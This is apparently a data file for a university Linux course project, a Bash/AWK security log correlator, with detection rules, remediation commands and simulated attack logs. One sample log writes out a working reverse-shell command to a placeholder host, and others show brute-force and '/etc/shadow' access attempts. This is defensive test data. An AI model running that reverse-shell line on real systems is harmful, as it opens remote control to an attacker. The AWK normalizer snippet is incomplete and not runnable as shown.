// ==============================================================================
// LOGSENTINEL: Predefined Data, Scenarios & Course Configuration
// Course: Linux & Shell Programming (CSET-213)
// Academic Year: 2025-26 (Odd Semester)
// Bennett University (The Times Group), Greater Noida
// Supervisor: Nitin Shukla, Assistant Professor
// ==============================================================================

window.LOGSENTINEL_DATA = {
  courseInfo: {
    courseCode: "CSET-213",
    courseTitle: "Linux & Shell Programming",
    academicYear: "2025-26 (Odd Semester)",
    institution: "School of Computer Science Engineering & Technology, Bennett University (The Times Group), Greater Noida, UP-201310, India",
    supervisor: "Nitin Shukla",
    supervisorRole: "Assistant Professor",
    projectTitle: "LOGSENTINEL: A Linux-Based Automated Security Event Correlation and Incident Detection Framework",
    teamMembers: ["Team Member 1", "Team Member 2", "Team Member 3"]
  },

  defaultConfig: {
    correlationWindow: 300,
    maxIncidentGap: 120,
    bruteForceThreshold: 3,
    bruteForceWindow: 60,
    sudoFailureThreshold: 2,
    firewallSpikeThreshold: 5,
    firewallSpikeWindow: 60,
    velocityWindow: 30,
    velocityMultiplier: 1.25,
    rootMultiplier: 1.30,
    multiSourceMultiplier: 1.20,
    frequencyBonusCap: 15,
    frequencyBonusStep: 3,
    thresholds: {
      low: 0,
      medium: 35,
      high: 60,
      critical: 85
    }
  },

  rules: [
    {
      id: "RULE_001",
      name: "SSH_BRUTE_FORCE_SUCCESS",
      baseWeight: 80,
      severity: "CRITICAL",
      mitreId: "T1110.001",
      mitreName: "Password Guessing / Brute Force",
      tactic: "Credential Access",
      description: "Multiple failed SSH login attempts followed by successful authentication from the same external IP within the correlation window.",
      remediation: "Block attacking IP via iptables/UFW, rotate user password, audit authorized SSH keys, enforce MFA or key-only authentication.",
      scriptCmd: "sudo iptables -A INPUT -s {ACTOR_IP} -j DROP && passwd -l {USER}"
    },
    {
      id: "RULE_002",
      name: "PRIVILEGE_ESCALATION_SUDO_ABUSE",
      baseWeight: 70,
      severity: "HIGH",
      mitreId: "T1548.003",
      mitreName: "Sudo and Sudo Caching",
      tactic: "Privilege Escalation",
      description: "Repeated sudo authentication failures or unauthorized execution of privileged commands by an unprivileged user.",
      remediation: "Review user permissions in /etc/sudoers, inspect user command history, suspend account pending security review.",
      scriptCmd: "sudo pkill -u {USER} && sudo usermod -L {USER}"
    },
    {
      id: "RULE_003",
      name: "PERSISTENCE_FILE_TAMPERING",
      baseWeight: 75,
      severity: "HIGH",
      mitreId: "T1053.003",
      mitreName: "Cron Persistence & Config Tampering",
      tactic: "Persistence",
      description: "Unauthorized modification of critical system persistence files (/etc/crontab, /etc/sudoers, /etc/passwd) or creation of executables in /tmp.",
      remediation: "Inspect file integrity via diff against backups, check crontabs with crontab -l, terminate sessions of modifying user.",
      scriptCmd: "sudo diff /etc/crontab /etc/crontab.bak; sudo rm -f /tmp/.backdoor.sh"
    },
    {
      id: "RULE_004",
      name: "REVERSE_SHELL_ROGUE_BEACON",
      baseWeight: 90,
      severity: "CRITICAL",
      mitreId: "T1059.004",
      mitreName: "Unix Shell Command and Scripting Interpreter",
      tactic: "Execution / C2",
      description: "Non-interactive service account (www-data, nobody) spawning an interactive shell (/bin/bash, /bin/sh) with an active outbound TCP socket.",
      remediation: "Immediately terminate process tree with kill -9, isolate host network interface, analyze payload binary, inspect web server access logs.",
      scriptCmd: "sudo kill -9 {PID}; sudo iptables -A OUTPUT -d {ACTOR_IP} -j DROP"
    },
    {
      id: "RULE_005",
      name: "REPEATED_AUTH_BURST",
      baseWeight: 45,
      severity: "MEDIUM",
      mitreId: "T1110.003",
      mitreName: "Password Spraying",
      tactic: "Credential Access",
      description: "Burst of failed login attempts from a single IP exceeding threshold without successful entry.",
      remediation: "Enforce SSH rate limiting via fail2ban, add source IP to temporary firewall blocklist.",
      scriptCmd: "sudo fail2ban-client set sshd banip {ACTOR_IP}"
    },
    {
      id: "RULE_006",
      name: "SUSPICIOUS_EXEC_IN_TMP",
      baseWeight: 60,
      severity: "HIGH",
      mitreId: "T1059",
      mitreName: "Command Execution in Writable Directory",
      tactic: "Execution",
      description: "Execution of binaries or scripts from temporary writable directories (/tmp, /dev/shm, /var/tmp).",
      remediation: "Mount /tmp and /dev/shm with noexec flag, quarantine dropped files, inspect parent process hierarchy.",
      scriptCmd: "sudo mount -o remount,noexec /tmp; sudo rm -f /tmp/*.sh"
    },
    {
      id: "RULE_007",
      name: "FIREWALL_DROP_SPIKE",
      baseWeight: 40,
      severity: "MEDIUM",
      mitreId: "T1046",
      mitreName: "Network Service Discovery / Port Scan",
      tactic: "Discovery",
      description: "Surge of dropped packets from a single source indicating active port scanning or reconnaissance probing.",
      remediation: "Drop traffic at border router/firewall, monitor target services for follow-on exploitation attempts.",
      scriptCmd: "sudo ufw insert 1 deny from {ACTOR_IP} to any"
    }
  ],

  scenarios: [
    {
      id: "scenario1",
      key: "normal_baseline",
      ruleId: null,
      name: "Scenario 1: Normal Baseline Operations",
      subtitle: "False-Positive Resistance Evaluation",
      description: "Simulates routine system administration: valid public key SSH authentications, benign sudo systemctl commands, routine Docker inspection, and scheduled cron executions. Validates that normal operations produce 0 false alerts.",
      expectedAlert: "NO INCIDENT DETECTED (Score < 35)",
      expectedScore: 0,
      expectedSeverity: "LOW",
      falsePositiveRate: "0.00%",
      mitreTactic: "Normal Administration",
      sources: ["auth.log", "syslog"],
      rawLogs: `Sep 20 09:00:01 server sshd[4012]: Accepted publickey for ubuntu from 10.0.0.5 port 54122 ssh2: RSA SHA256:abc123legitkey
Sep 20 09:00:02 server systemd-logind[900]: New session 12 of user ubuntu.
Sep 20 09:05:14 server sudo:   ubuntu : TTY=pts/0 ; PWD=/home/ubuntu ; USER=root ; COMMAND=/bin/systemctl status nginx
Sep 20 09:12:30 server sshd[4250]: Accepted publickey for developer from 10.0.0.12 port 58912 ssh2: RSA SHA256:def456devkey
Sep 20 09:15:00 server sudo:   developer : TTY=pts/1 ; PWD=/home/developer ; USER=root ; COMMAND=/usr/bin/docker ps
Sep 20 09:25:00 server CRON[5120]: (root) CMD (/usr/local/bin/logrotate /etc/logrotate.conf)
Sep 20 09:30:00 server sshd[4012]: Received disconnect from 10.0.0.5 port 54122:11: disconnected by user
Sep 20 09:30:01 server systemd-logind[900]: Session 12 of user ubuntu logged out.
Sep 20 10:00:01 server sudo:   root : TTY=unknown ; PWD=/root ; USER=root ; COMMAND=/usr/bin/apt-get update`
    },
    {
      id: "scenario2",
      key: "ssh_brute_force",
      ruleId: "RULE_001",
      name: "Scenario 2: SSH Brute-Force to Compromised Account",
      subtitle: "Credential Access & Account Takeover",
      description: "An external attacker (198.51.100.42) conducts a dictionary brute-force attack against common usernames (admin, test, root), discovers credentials for sysadmin, and successfully authenticates within 22 seconds.",
      expectedAlert: "SSH_BRUTE_FORCE_SUCCESS (RULE_001)",
      expectedScore: 100,
      expectedSeverity: "CRITICAL",
      falsePositiveRate: "0.00%",
      mitreTactic: "T1110.001 - Password Guessing",
      sources: ["auth.log"],
      rawLogs: `Sep 20 14:15:02 server sshd[12401]: Failed password for invalid user admin from 198.51.100.42 port 48102 ssh2
Sep 20 14:15:06 server sshd[12403]: Failed password for invalid user test from 198.51.100.42 port 48104 ssh2
Sep 20 14:15:10 server sshd[12405]: Failed password for root from 198.51.100.42 port 48106 ssh2
Sep 20 14:15:14 server sshd[12408]: Failed password for sysadmin from 198.51.100.42 port 48108 ssh2
Sep 20 14:15:18 server sshd[12411]: Failed password for sysadmin from 198.51.100.42 port 48110 ssh2
Sep 20 14:15:24 server sshd[12415]: Accepted password for sysadmin from 198.51.100.42 port 48114 ssh2
Sep 20 14:15:25 server systemd-logind[900]: New session 34 of user sysadmin.`
    },
    {
      id: "scenario3",
      key: "privilege_escalation",
      ruleId: "RULE_002",
      name: "Scenario 3: Privilege Escalation & Sudo Abuse",
      subtitle: "Unauthorized Elevation & Password Guessing",
      description: "A low-privileged user account (guest) logs in and repeatedly executes unauthorized privileged commands (/bin/bash, /usr/bin/passwd root, /bin/cat /etc/shadow) triggering sudoers violations and failed su attempts.",
      expectedAlert: "PRIVILEGE_ESCALATION_SUDO_ABUSE (RULE_002)",
      expectedScore: 100,
      expectedSeverity: "CRITICAL",
      falsePositiveRate: "0.00%",
      mitreTactic: "T1548.003 - Sudo and Sudo Caching",
      sources: ["auth.log"],
      rawLogs: `Sep 20 15:20:00 server sshd[13100]: Accepted password for guest from 192.168.1.180 port 52340 ssh2
Sep 20 15:20:01 server systemd-logind[900]: New session 45 of user guest.
Sep 20 15:20:10 server sudo:   guest : user NOT in sudoers ; TTY=pts/2 ; PWD=/home/guest ; USER=root ; COMMAND=/bin/bash
Sep 20 15:20:18 server sudo:   guest : 1 incorrect password attempt ; TTY=pts/2 ; PWD=/home/guest ; USER=root ; COMMAND=/usr/bin/passwd root
Sep 20 15:20:25 server sudo:   guest : 1 incorrect password attempt ; TTY=pts/2 ; PWD=/home/guest ; USER=root ; COMMAND=/bin/cat /etc/shadow
Sep 20 15:20:30 server su[13210]: FAILED SU (to root) guest on pts/2`
    },
    {
      id: "scenario4",
      key: "persistence_tampering",
      ruleId: "RULE_003",
      name: "Scenario 4: Persistence Creation & Sensitive File Tampering",
      subtitle: "Crontab Backdoor & Staged Dropper in /tmp",
      description: "An administrative session establishes access, edits the system crontab table, trips file integrity monitoring for /etc/crontab (md5 changed), and drops an executable backdoor script in /tmp/.backdoor.sh.",
      expectedAlert: "PERSISTENCE_FILE_TAMPERING (RULE_003)",
      expectedScore: 100,
      expectedSeverity: "CRITICAL",
      falsePositiveRate: "0.00%",
      mitreTactic: "T1053.003 - Cron Persistence",
      sources: ["auth.log", "audit/file_changes"],
      rawLogs: `Sep 20 16:00:05 server sshd[14500]: Accepted password for sysadmin from 192.168.1.105 port 55102 ssh2
Sep 20 16:00:06 server systemd-logind[900]: New session 50 of user sysadmin.
Sep 20 16:00:15 server sudo:   sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/bin/vi /etc/crontab
1789920020|2026-09-20 16:00:20|audit|FILE_MODIFIED|HIGH|root|local|0|Sensitive configuration file modified: /etc/crontab (md5 changed)
Sep 20 16:00:40 server sudo:   sysadmin : TTY=pts/0 ; PWD=/home/sysadmin ; USER=root ; COMMAND=/bin/chmod +x /tmp/.backdoor.sh
1789920045|2026-09-20 16:00:45|audit|FILE_MODIFIED|HIGH|root|local|0|Suspicious executable created in temporary path: /tmp/.backdoor.sh`
    },
    {
      id: "scenario5",
      key: "reverse_shell",
      ruleId: "RULE_004",
      name: "Scenario 5: Web Exploit and Rogue Reverse Shell",
      subtitle: "Service Account Hijack & Remote C2 Socket",
      description: "An external adversary exploits a file upload flaw in Nginx/PHP. The service account (www-data) spawns an interactive /bin/bash shell connected to remote C2 listener 203.0.113.88 on port 4444.",
      expectedAlert: "REVERSE_SHELL_ROGUE_BEACON (RULE_004)",
      expectedScore: 100,
      expectedSeverity: "CRITICAL",
      falsePositiveRate: "0.00%",
      mitreTactic: "T1059.004 - Unix Shell C2",
      sources: ["syslog", "live_process_sockets"],
      rawLogs: `Sep 20 17:10:15 server nginx[2400]: 203.0.113.88 - - [20/Sep/2026:17:10:15 +0000] "POST /api/upload.php HTTP/1.1" 200 452 "-" "python-requests/2.28"
Sep 20 17:10:18 server kernel: [UFW BLOCK] IN=eth0 OUT= MAC=... SRC=203.0.113.88 DST=192.168.1.10 PROTO=TCP SPT=59124 DPT=8080
1789924220|2026-09-20 17:10:20|process|REVERSE_SHELL|CRITICAL|www-data|local|15400|Suspicious interactive shell spawned by service account: www-data /bin/bash -i >& /dev/tcp/203.0.113.88/4444 0>&1 (PID 15400)
1789924225|2026-09-20 17:10:25|network|SUSPICIOUS_OUTBOUND|CRITICAL|www-data|203.0.113.88|15400|Outbound connection established to suspicious port: 192.168.1.50:49210 -> 203.0.113.88:4444 (Proc: bash)`
    }
  ],

  bashScripts: {
    normalizer: `#!/usr/bin/env bash
# lib/normalizer.sh - AWK-based heterogeneous stream normalizer
normalize_raw_stream() {
    local raw_input="$1"
    local normalized_output="$2"

    awk -F'|' '
    BEGIN {
        months["Jan"]=1; months["Feb"]=2; months["Mar"]=3; months["Apr"]=4;
        months["May"]=5; months["Jun"]=6; months["Jul"]=7; months["Aug"]=8;
        months["Sep"]=9; months["Oct"]=10; months["Nov"]=11; months["Dec"]=12;
        ref_year = 2026;
    }
    # Direct pass-through if line is already 9-field normalized
    if (NF >= 9 && $1 ~ /^[0-9]{9,11}$/) {
        print $1 "|" $2 "|" $3 "|" $4 "|" $5 "|" $6 "|" $7 "|" $8 "|" $9;
        next;
    }
    # Parse traditional Linux syslog / auth.log lines
    if ($0 ~ /sshd\\[[0-9]+\\]: Failed password/) {
        # Extract user, IP, PID using match()
        match($0, /for (invalid user )?([^ ]+)/, u);
        match($0, /from ([0-9.]+)/, ip);
        match($0, /sshd\\[([0-9]+)\\]/, pid);
        print epoch "|" human_time "|auth|SSH_FAILED|WARNING|" u[2] "|" ip[1] "|" pid[1] "|Failed SSH password attempt";
        next;
    }
    ' "$raw_input" | sort -t'|' -k1,1n > "$normalized_output"
}`,
    correlator: `#!/usr/bin/env bash
# lib/correlator.sh - Sliding-window temporal correlation engine
correlate_events() {
    local norm_file="$1"
    local outdir="$2"
    local window="\${CORRELATION_WINDOW_SECONDS:-300}"

    awk -F'|' -v outdir="$outdir" -v window="$window" '
    {
        n++;
        ev_epoch[n] = $1+0; ev_type[n] = $4; ev_ip[n] = $7; ev_user[n] = $6; ev_raw[n] = $0;
    }
    END {
        # PASS 1: Detect SSH Brute-Force to Compromised Account
        for (i = 1; i <= n; i++) {
            if (ev_type[i] == "SSH_FAILED") {
                src_ip = ev_ip[i]; fail_count = 1;
                for (j = i + 1; j <= n; j++) {
                    if (ev_epoch[j] - ev_epoch[i] > window) break;
                    if (ev_type[j] == "SSH_FAILED" && ev_ip[j] == src_ip) fail_count++;
                    if (ev_type[j] == "SSH_SUCCESS" && ev_ip[j] == src_ip && fail_count >= 3) {
                        # Incident detected! Write candidate file
                        print "PATTERN=SSH_BRUTE_FORCE_SUCCESS" > (outdir "/incident.cand");
                        break;
                    }
                }
            }
        }
    }' "$norm_file"
}`,
    scorer: `#!/usr/bin/env bash
# lib/scorer.sh - Explainable Weighted Risk Scoring Matrix
# Math: Score = min(100, (BaseWeight * VelocityMult * RootMult * MultiSrcMult) + FreqBonus)
score_incident() {
    local base_weight=80
    local velocity_multiplier=1.0
    local root_multiplier=1.0
    local multi_source_multiplier=1.0
    local frequency_bonus=0

    # Rapid attack velocity (< 30 seconds)
    if [[ $time_span -gt 0 && $time_span -le 30 ]]; then
        velocity_multiplier=1.25
    fi

    # Root target critical factor
    if [[ "$target_user" == "root" ]]; then
        root_multiplier=1.30
    fi

    # Multi-source corroboration
    if [[ $source_count -gt 1 ]]; then
        multi_source_multiplier=1.20
    fi

    final_score=$(awk -v b="$base_weight" -v vm="$velocity_multiplier" \\
                      -v rm="$root_multiplier" -v mm="$multi_source_multiplier" \\
                      -v fb="$frequency_bonus" '
        BEGIN {
            raw = (b * vm * rm * mm) + fb;
            if (raw > 100) raw = 100;
            printf "%.0f", raw;
        }')
}`
  },

  ganttTasks: [
    { name: "Linux & Bash fundamentals", weeks: [1, 2], status: "Completed" },
    { name: "Problem study & requirements", weeks: [1, 2], status: "Completed" },
    { name: "Architecture & data format design", weeks: [2, 3], status: "Completed" },
    { name: "Log collection & parsing module", weeks: [3, 4], status: "Completed" },
    { name: "Correlation & pattern detection", weeks: [4, 5], status: "Completed" },
    { name: "Risk scoring & incident timeline", weeks: [5, 6], status: "Completed" },
    { name: "Reporting & automation", weeks: [6, 7], status: "Completed" },
    { name: "Integration, testing & debugging", weeks: [7, 8], status: "Completed" },
    { name: "Final report & presentation", weeks: [7, 8], status: "Completed" }
  ]
};
